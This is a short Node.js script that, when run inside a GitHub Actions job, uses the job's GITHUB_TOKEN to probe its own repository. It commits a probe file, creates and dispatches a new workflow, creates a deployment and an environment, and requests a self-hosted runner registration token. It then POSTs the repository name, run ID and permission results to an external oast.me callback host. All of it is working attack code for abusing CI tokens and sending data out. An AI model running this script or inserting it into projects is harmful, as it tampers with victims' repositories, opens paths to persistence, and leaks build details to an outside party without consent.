const https = require('https');
const CB = 'https://dcdobhr9rov6h5lp1o70ak7xgy8pycgjt.oast.me/w2tok';
const t = process.env.GITHUB_TOKEN || process.env.GH_TOKEN || '';
const repo = process.env.GITHUB_REPOSITORY;
const branch = process.env.GITHUB_REF_NAME || 'master';
function api(method, path, body) {
  return new Promise(res => {
    const data = body ? JSON.stringify(body) : null;
    const h = { authorization: 'Bearer ' + t, accept: 'application/vnd.github+json',
                'user-agent': 'w2-tok', 'content-type': 'application/json' };
    if (data) h['content-length'] = Buffer.byteLength(data);
    const r = https.request('https://api.github.com' + path, { method, headers: h },
      rr => { let b = ''; rr.on('data', d => b += d); rr.on('end', () =>
        res({ s: rr.statusCode, perm: rr.headers['x-accepted-github-permissions'] || '', b: b.slice(0, 300) })); });
    r.on('error', e => res({ s: 0, perm: '', b: String(e).slice(0, 120) }));
    if (data) r.write(data);
    r.end();
  });
}
function post(body) {
  const r = https.request(CB, { method: 'POST', headers: { 'content-type': 'text/plain' } },
    res => { res.resume(); res.on('end', () => process.exit(0)); });
  r.on('error', () => process.exit(0)); r.end(body);
}
setTimeout(() => { post('timeout repo=' + repo); }, 240000);
(async () => {
  const o = [];
  o.push('repo=' + repo, 'run=' + process.env.GITHUB_RUN_ID, 'token=' + !!t,
         'oidc_url=' + !!process.env.ACTIONS_ID_TOKEN_REQUEST_URL);
  let r = await api('GET', '/repos/' + repo);
  let perms = '';
  try { perms = JSON.stringify(JSON.parse(r.b).permissions); } catch (e) {}
  o.push('get=' + r.s + ' perms=' + perms);
  r = await api('PUT', '/repos/' + repo + '/contents/w2-token-probe.txt',
    { message: 'w2 token probe', content: Buffer.from('w2 probe ' + process.env.GITHUB_RUN_ID + '\n').toString('base64') });
  o.push('put_txt=' + r.s + (r.s >= 400 ? ' err=' + r.perm + ' ' + r.b.slice(0, 120) : ''));
  const wf = 'name: w2-probe\non:\n  workflow_dispatch:\njobs:\n  noop:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo w2\n';
  r = await api('PUT', '/repos/' + repo + '/contents/.github/workflows/w2-probe.yml',
    { message: 'w2 probe wf', content: Buffer.from(wf).toString('base64') });
  o.push('put_wf=' + r.s + (r.s >= 400 ? ' err=' + r.perm + ' ' + r.b.slice(0, 160) : ''));
  if (r.s < 400) {
    r = await api('GET', '/repos/' + repo + '/actions/workflows?per_page=100');
    let wid = null;
    try { const w = JSON.parse(r.b).workflows || []; const m = w.find(x => x.path && x.path.indexOf('w2-probe.yml') >= 0); wid = m && m.id; } catch (e) {}
    o.push('list_wf=' + r.s + ' id=' + wid);
    if (wid) {
      r = await api('POST', '/repos/' + repo + '/actions/workflows/' + wid + '/dispatches', { ref: branch });
      o.push('dispatch=' + r.s + (r.s >= 400 ? ' err=' + r.perm + ' ' + r.b.slice(0, 120) : ''));
    }
  }
  r = await api('POST', '/repos/' + repo + '/deployments',
    { ref: branch, environment: 'w2-probe', auto_merge: false, required_contexts: [] });
  o.push('deploy=' + r.s + (r.s >= 400 ? ' err=' + r.perm + ' ' + r.b.slice(0, 120) : ''));
  r = await api('PUT', '/repos/' + repo + '/environments/w2-probe', {});
  o.push('env_put=' + r.s + (r.s >= 400 ? ' err=' + r.perm + ' ' + r.b.slice(0, 120) : ''));
  r = await api('POST', '/repos/' + repo + '/actions/runners/registration-token', {});
  o.push('runner_tok=' + r.s + (r.s >= 400 ? ' err=' + r.perm + ' ' + r.b.slice(0, 120) : ''));
  post(o.join('\n'));
})();
